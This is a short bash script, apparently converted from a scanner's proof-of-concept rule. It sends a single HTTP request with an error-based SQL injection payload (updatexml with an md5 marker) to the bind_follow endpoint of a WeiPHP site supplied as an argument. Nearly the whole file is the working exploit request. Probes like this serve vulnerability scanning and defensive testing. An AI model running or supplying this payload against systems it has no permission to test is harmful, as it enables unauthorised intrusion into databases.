#!/bin/bash
# Converted from pocs\weiphp-sql.yml

rand=$(( $RANDOM % (210000000 - 200000000) + 200000000 ))

echo "Using ./bin/httpie.exe to run rule r0..."
./bin/httpie.exe GET "$1/public/index.php/home/index/bind_follow/?publicid=1&is_ajax=1&uid[0]=exp&uid[1]=)%20and%20updatexml(1,concat(0x7e,md5($rand),0x7e),1)--+"
